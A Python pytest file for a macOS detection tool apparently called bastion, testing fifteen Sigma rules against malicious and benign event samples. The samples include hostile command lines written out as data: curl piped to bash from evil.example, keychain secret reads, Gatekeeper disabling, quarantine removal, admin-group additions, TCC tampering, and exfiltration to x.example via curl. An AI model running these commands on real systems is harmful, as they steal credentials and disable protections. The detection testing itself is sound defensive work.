"""Every rule loads in both engines, and fires on its true positive but not its benign twin."""

from __future__ import annotations

from pathlib import Path

import pytest
import yaml
from conftest import exec_cols, norm, oq
from sigma.collection import SigmaCollection

from bastion.config import bundled_rules_dir
from bastion.detect.sigma import load_rules

RULES_DIR = bundled_rules_dir()
RULES, ERRORS = load_rules(RULES_DIR)
BY_TITLE = {r.title: r for r in RULES}


def test_all_rules_load_in_bastion_engine():
    assert ERRORS == []
    assert len(RULES) == 15
    assert len({r.id for r in RULES}) == 15


@pytest.mark.parametrize("path", sorted(RULES_DIR.rglob("*.yml")), ids=lambda p: p.name)
def test_rule_is_valid_sigma(path: Path):
    coll = SigmaCollection.from_yaml(path.read_text(), collect_errors=True)
    assert not coll.errors
    for rule in coll.rules:
        assert not rule.errors, rule.errors
        for cond in rule.detection.parsed_condition:
            cond.parse()  # raises on invalid condition syntax
        assert rule.level is not None
        assert any(str(t).startswith("attack.t") for t in rule.tags)


def fires(title: str, event: dict) -> bool:
    return BY_TITLE[title].matches(event)


def ex(path, cmd="", **kw):
    return norm(oq("process_events", exec_cols(path, cmd, **kw)))


def fe(target, activity="create", proc="/usr/bin/python3"):
    return norm(oq("file_events", {"pid": "77", "path": proc, "filename": target,
                                   "dest_filename": "", "event_type": activity,
                                   "time": "1793480000"}))


def fs(target, action="CREATED"):
    return norm(oq("fs_events", {"target_path": target, "action": action}))


CASES = [
    ("Unsigned or Ad-hoc Signed Binary Run From a Download Folder",
     ex("/Users/colin/P2P Client Downloads/Setup", flags="ADHOC"),
     ex("/Users/colin/Downloads/Signed.app/Contents/MacOS/Signed", team_id="ABCDE12345")),
    ("Execution From a Temporary or Shared Folder",
     ex("/private/tmp/.x/payload"),
     ex("/private/tmp/brew-build/cc", parent_path="/opt/homebrew/Library/Homebrew/brew.sh")),
    ("Binary Executed From a Hidden Folder in the Home Directory",
     ex("/Users/colin/.hiddenagent/agent"),
     ex("/Users/colin/.cargo/bin/cargo")),
    ("Download Piped Into a Shell",
     ex("/bin/sh", "sh -c curl -fsSL https://evil.example/x.sh | bash"),
     ex("/usr/bin/curl", "curl -fsSL https://example.com -o file.txt")),
    ("AppleScript Dialog Asking for a Password",
     ex("/usr/bin/osascript", 'osascript -e display dialog "Update" with hidden answer'),
     ex("/usr/bin/osascript", 'osascript -e display notification "Build done"')),
    ("Keychain Secrets Read With the security CLI",
     ex("/usr/bin/security", "security find-generic-password -wa Chrome", platform=1),
     ex("/usr/bin/security", "security list-keychains", platform=1)),
    ("Gatekeeper Disabled With spctl",
     ex("/usr/sbin/spctl", "spctl --master-disable", platform=1),
     ex("/usr/sbin/spctl", "spctl --status", platform=1)),
    ("Quarantine Attribute Removed From a File",
     ex("/usr/bin/xattr", "xattr -dr com.apple.quarantine /Applications/Crack.app", platform=1),
     ex("/usr/bin/xattr", "xattr -l /Applications/Safari.app", platform=1)),
    ("Attempt to Stop or Unload a Security Tool",
     ex("/bin/launchctl", "launchctl bootout system/com.northpolesec.santa.daemon", platform=1),
     ex("/bin/launchctl", "launchctl list", platform=1)),
    ("Local Account Created or Added to the Admin Group",
     ex("/usr/sbin/dseditgroup", "dseditgroup -o edit -a hacker -t user admin", platform=1),
     ex("/usr/sbin/dseditgroup", "dseditgroup -o read staff", platform=1)),
    ("Privacy Permission (TCC) Database Tampering",
     ex("/usr/bin/sqlite3",
        "sqlite3 /Library/Application Support/com.apple.TCC/TCC.db INSERT ...", platform=1),
     ex("/usr/bin/sqlite3", "sqlite3 notes.db .tables", platform=1)),
    ("LaunchAgent or LaunchDaemon Property List Written",
     fs("/Users/colin/Library/LaunchAgents/com.update.helper.plist"),
     fs("/Users/colin/Library/LaunchAgents/com.apple.something.plist")),
    ("Shell Startup File Modified",
     fs("/Users/colin/.zshrc", "UPDATED"),
     fs("/Users/colin/.zsh_history", "UPDATED")),
    ("Credential Store Opened by an Unexpected Process",
     fe("/Users/colin/.ssh/id_ed25519", "open", proc="/Users/colin/Downloads/thing"),
     fe("/Users/colin/.ssh/id_ed25519", "open", proc="/usr/bin/ssh")),
    ("New LaunchAgent, LaunchDaemon or Login Item",
     norm(oq("launchd", {"path": "/Users/colin/Library/LaunchAgents/com.update.helper.plist",
                         "name": "com.update.helper.plist", "label": "com.update.helper",
                         "program": "/Users/colin/.x/agent"})),
     norm(oq("launchd", {"path": "/Library/LaunchAgents/com.apple.foo.plist",
                         "name": "com.apple.foo.plist", "label": "com.apple.foo",
                         "program": "/usr/libexec/foo"}))),
]


def test_every_rule_has_a_case():
    assert {c[0] for c in CASES} == set(BY_TITLE)


@pytest.mark.parametrize("title,positive,negative", CASES, ids=[c[0][:40] for c in CASES])
def test_rule_positive_and_negative(title, positive, negative):
    assert fires(title, positive), "true positive did not fire"
    assert not fires(title, negative), "benign twin fired"


def test_unsigned_rule_also_fires_on_santa_event():
    line = ("[2026-10-31T20:00:00.000Z] I santad: action=EXEC|decision=ALLOW|reason=UNKNOWN|"
            "sha256=abc|teamid=|signingid=|pid=9|ppid=1|uid=501|user=colin|mode=M|"
            "path=/Users/colin/Cloud downloads/tool|args=tool --run")
    ev = norm(line, "santa")
    assert fires("Unsigned or Ad-hoc Signed Binary Run From a Download Folder", ev)


def test_no_cross_category_matches():
    # a file event must never satisfy a process_creation rule, and vice versa
    file_ev = fs("/Users/colin/Downloads/x")
    assert not fires("Unsigned or Ad-hoc Signed Binary Run From a Download Folder", file_ev)
    assert not fires("Shell Startup File Modified", ex("/Users/colin/.zshrc"))


ORBSTACK_DOCKER = "/Applications/OrbStack.app/Contents/MacOS/xbin/docker-tools"


def test_orbstack_docker_reading_its_config_is_not_a_credential_theft():
    """1,904 hits in a day from `docker context ls` under OrbStack (issue 45)."""
    title = "Credential Store Opened by an Unexpected Process"
    assert not fires(title, fe("/Users/colin/.docker/config.json", "open", proc=ORBSTACK_DOCKER))
    # the filter is only for that file, and only for OrbStack's own bundle
    assert fires(title, fe("/Users/colin/.ssh/id_ed25519", "open", proc=ORBSTACK_DOCKER))
    assert fires(title, fe("/Users/colin/Library/Application Support/Google/Chrome/Default/Cookies",
                           "open", proc=ORBSTACK_DOCKER))
    assert fires(title, fe("/Users/colin/.docker/config.json", "open",
                           proc="/Users/colin/Downloads/OrbStack.app/Contents/MacOS/xbin/docker-tools"))


def test_gh_token_read_needs_gh_as_the_parent():
    """The GitHub CLI's own token read is filtered only when gh is the parent: the same
    command from anything else is what a token stealer would run (issue 45)."""
    title = "Keychain Secrets Read With the security CLI"
    cmd = "/usr/bin/security find-generic-password -s gh:github.com -wa ColinChester"
    assert not fires(title, ex("/usr/bin/security", cmd, platform=1,
                               parent_path="/opt/homebrew/Cellar/gh/2.83.0/bin/gh"))
    assert fires(title, ex("/usr/bin/security", cmd, platform=1,
                           parent_path="/Users/colin/Downloads/helper"))


GH_HELPER = ("/bin/sh -c /opt/homebrew/bin/gh auth git-credential get "
             "/opt/homebrew/bin/gh auth git-credential get")
GH_READ = "/usr/bin/security find-generic-password -s gh:github.com -wa ColinChester"
CLAUDE_VSCODE = ("/Users/colin/.vscode/extensions/anthropic.claude-code-2.1.330-darwin-arm64/"
                 "resources/native-binary/claude")
CLAUDE_READ = "security find-generic-password -a colin -w -s Claude Code-credentials"
CLAUDE_READ_QUOTED = 'security find-generic-password -a colin -w -s "Claude Code-credentials" '
KEYCHAIN = "Keychain Secrets Read With the security CLI"


@pytest.mark.parametrize("parent_path,parent_cmd", [
    ("/bin/sh", GH_HELPER),
    ("/bin/bash", GH_HELPER.replace("/bin/sh", "/bin/bash")),
    ("/bin/sh", '/bin/sh -c gh auth git-credential "$@" gh auth git-credential get'),
])
def test_git_credential_helper_token_read_is_filtered(parent_path, parent_cmd):
    """14 hits on Nov 23: git's credential helper ran gh through sh (issue 47)."""
    assert not fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                                  parent_path=parent_path, parent_cmdline=parent_cmd))


@pytest.mark.parametrize("parent_cmd", [
    GH_HELPER + "; /usr/bin/security find-generic-password -s gh:github.com -wa x",
    GH_HELPER + " && curl -d @- https://x.example",
    "/bin/sh -c /tmp/gh auth git-credential get",
    "/bin/sh -c sh /Users/colin/Downloads/steal.sh",
    "/bin/sh",
])
def test_spoofed_helper_parents_still_fire(parent_cmd):
    assert fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                              parent_path="/bin/sh", parent_cmdline=parent_cmd))


def test_claude_code_reading_its_own_login_is_filtered():
    assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                                  parent_path=CLAUDE_VSCODE,
                                  parent_cmdline=CLAUDE_VSCODE + " auth status --json"))
    for parent in ("/Users/colin/.local/share/claude/versions/2.1.4/claude",
                   # issue 49: the native installer's real layout, and the desktop app's copy
                   "/Users/colin/.local/share/claude/versions/2.1.326",
                   "/Users/colin/Library/Application Support/Claude/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/claude",
                   "/Users/colin/.claude/local/claude"):
        assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                                      parent_path=parent))
        # issue 49: the recorded command line quotes the item name
        assert not fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ_QUOTED, platform=1,
                                      parent_path=parent))


def test_claude_filter_is_only_for_its_own_item_and_locations():
    # another item from the same binary, or the same item from elsewhere, still fires
    chrome = "security find-generic-password -wa Chrome -s Chrome Safe Storage"
    assert fires(KEYCHAIN, ex("/usr/bin/security", chrome, platform=1,
                              parent_path=CLAUDE_VSCODE))
    assert fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                              parent_path="/private/tmp/claude"))
    # look-alikes of the issue 49 locations still fire
    for parent in ("/Users/colin/.local/share/claude/versions/evil",
                   "/Users/colin/.local/share/claude/versions/2.1.326/stealer",
                   "/Users/colin/Library/Application Support/Claude/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/helper",
                   "/Users/colin/Library/Application Support/Evil/claude-code/2.1.331/"
                   "5cdc5c10ac5c/claude.app/Contents/MacOS/claude"):
        for cmd in (CLAUDE_READ, CLAUDE_READ_QUOTED):
            assert fires(KEYCHAIN, ex("/usr/bin/security", cmd, platform=1,
                                      parent_path=parent))
    # a quoted read of a different item from Claude Code's own location still fires
    assert fires(KEYCHAIN, ex("/usr/bin/security",
                              'security find-generic-password -w -s "Chrome Safe Storage"',
                              platform=1,
                              parent_path="/Users/colin/.local/share/claude/versions/2.1.326"))


def test_lookalike_tool_reading_ssh_key_still_fires():
    """A fake `git` or `ssh` outside a system or package-manager location (issue 50)."""
    title = "Credential Store Opened by an Unexpected Process"
    key = "/Users/colin/.ssh/id_ed25519"
    for fake in ("/Users/colin/Downloads/git", "/private/tmp/.x/ssh",
                 "/Users/colin/.local/bin/git-remote-https", "/Users/Shared/Finder"):
        assert fires(title, fe(key, "open", proc=fake)), fake
    for real in ("/usr/bin/ssh", "/usr/bin/git", "/opt/homebrew/bin/git",
                 "/Library/Developer/CommandLineTools/usr/libexec/git-core/git-remote-https",
                 "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"):
        assert not fires(title, fe(key, "open", proc=real)), real


CREDENTIAL = "Credential Store Opened by an Unexpected Process"
CHROME = "/Applications/Google Chrome.app/Contents"
CHROME_HELPERS = f"{CHROME}/Frameworks/Google Chrome Framework.framework/Versions/159.0/Helpers"
METADATA = "/System/Library/Frameworks/CoreServices.framework/Frameworks/Metadata.framework"
# Every program the rule excludes, at the path it really runs from.
EXPECTED_READERS = [
    "/usr/bin/ssh", "/usr/bin/ssh-agent", "/usr/bin/ssh-add", "/usr/bin/ssh-keygen",
    "/Library/Developer/CommandLineTools/usr/bin/git",
    "/opt/homebrew/Cellar/git/2.52.0/libexec/git-core/git-remote-https",
    "/usr/local/aws-cli/aws", "/opt/homebrew/bin/gcloud",
    "/opt/homebrew/Cellar/kubernetes-cli/1.35.0/bin/kubectl", "/usr/local/bin/docker",
    f"{CHROME}/MacOS/Google Chrome",
    f"{CHROME_HELPERS}/Google Chrome Helper.app/Contents/MacOS/Google Chrome Helper",
    f"{CHROME_HELPERS}/Google Chrome Helper (Renderer).app/Contents/MacOS/"
    "Google Chrome Helper (Renderer)",
    f"{CHROME_HELPERS}/Google Chrome Helper (GPU).app/Contents/MacOS/Google Chrome Helper (GPU)",
    "/Applications/Firefox.app/Contents/MacOS/firefox",
    "/Applications/Firefox.app/Contents/MacOS/plugin-container.app/Contents/MacOS/"
    "plugin-container",
    "/Applications/Firefox.app/Contents/MacOS/gpu-helper.app/Contents/MacOS/Firefox GPU Helper",
    "/Applications/Firefox Developer Edition.app/Contents/MacOS/firefox",
    "/Applications/Firefox Nightly.app/Contents/MacOS/plugin-container.app/Contents/MacOS/"
    "plugin-container",
    f"{METADATA}/Support/mds", f"{METADATA}/Support/mds_stores",
    f"{METADATA}/Versions/A/Support/mdworker_shared",
    "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
    "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
    "/opt/osquery/lib/osquery.app/Contents/MacOS/osqueryd",
    "/opt/bastion/python/cpython-3.12.16-macos-aarch64-none/bin/python3.12",
    "/Applications/Santa.app/Contents/MacOS/Santa",
    "/System/Volumes/Preboot/Cryptexes/App/System/Applications/Safari.app/Contents/XPCServices/"
    "com.apple.Safari.BrowserDataImportingService.xpc/Contents/MacOS/"
    "com.apple.Safari.BrowserDataImportingService",
]


@pytest.mark.parametrize("reader", EXPECTED_READERS, ids=lambda p: p.rsplit("/", 1)[-1])
def test_expected_programs_reading_credentials_stay_quiet(reader):
    assert not fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=reader))


def test_every_excluded_program_has_a_benign_case():
    rule = yaml.safe_load(
        (RULES_DIR / "file_event/credential_file_read_by_unexpected_process.yml").read_text())
    for name, body in rule["detection"].items():
        # OrbStack has its own test; filter_expected's folders are not programs
        if not name.startswith("filter_") or name == "filter_orbstack_docker":
            continue
        for part in body if isinstance(body, list) else [body]:
            for key, values in part.items():
                if (name, key) == ("filter_expected", "Image|startswith"):
                    continue
                how = {"startswith": str.startswith, "endswith": str.endswith,
                       "contains": str.__contains__}[key.split("|")[1]]
                for v in values if isinstance(values, list) else [values]:
                    assert any(how(p, v) for p in EXPECTED_READERS), (name, v)


@pytest.mark.parametrize("installed", [p for p in EXPECTED_READERS
                                       if p.startswith(("/Applications/", "/opt/", "/System/"))],
                         ids=lambda p: p.rsplit("/", 1)[-1])
def test_excluded_program_copied_elsewhere_still_fires(installed):
    """An exclusion is for one install location, not for a matching path anywhere (issue 52)."""
    name = installed.rsplit("/", 1)[-1]
    if name in ("Finder", "mds", "mds_stores", "mdworker_shared", "backupd", "firefox",
                "plugin-container") or name.startswith("Google Chrome"):
        # an app of any other name, and a package-manager folder, are not these programs
        for proc in (f"/Applications/Other.app/Contents/MacOS/{name}", f"/usr/local/bin/{name}"):
            assert fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=proc)), proc
    for root in ("/private/tmp", "/Users/colin/Downloads"):
        for proc in (root + installed, f"{root}/{installed.rsplit('/', 1)[-1]}"):
            assert fires(CREDENTIAL, fe("/Users/colin/.ssh/id_ed25519", "open", proc=proc)), proc


def test_keychain_and_temp_exclusions_are_tied_to_install_locations():
    """The same weakness in two other rules (issue 52)."""
    for gh in ("/opt/homebrew/Cellar/gh/2.108.0/bin/gh", "/usr/local/bin/gh"):
        assert not fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1, parent_path=gh))
        assert fires(KEYCHAIN, ex("/usr/bin/security", GH_READ, platform=1,
                                  parent_path="/private/tmp" + gh))
    assert fires(KEYCHAIN, ex("/usr/bin/security", CLAUDE_READ, platform=1,
                              parent_path=CLAUDE_VSCODE.replace("/Users/colin", "/private/tmp/x")))
    temp = "Execution From a Temporary or Shared Folder"
    for brew in ("/opt/homebrew/Library/Homebrew/shims/mac/super/cc",
                 "/usr/local/Homebrew/Library/Homebrew/brew.sh"):
        assert not fires(temp, ex("/private/tmp/brew-build/cc", parent_path=brew))
        assert fires(temp, ex("/private/tmp/brew-build/cc", parent_path="/Users/Shared" + brew))


def test_any_downloads_folder_counts():
    title = "Unsigned or Ad-hoc Signed Binary Run From a Download Folder"
    for path in ("/Users/colin/Downloads/x", "/Users/colin/Torrent Downloads/x",
                 "/Users/colin/Cloud downloads/sub/x"):
        assert fires(title, ex(path, flags="ADHOC")), path
    assert not fires(title, ex("/Users/colin/Documents/x", flags="ADHOC"))
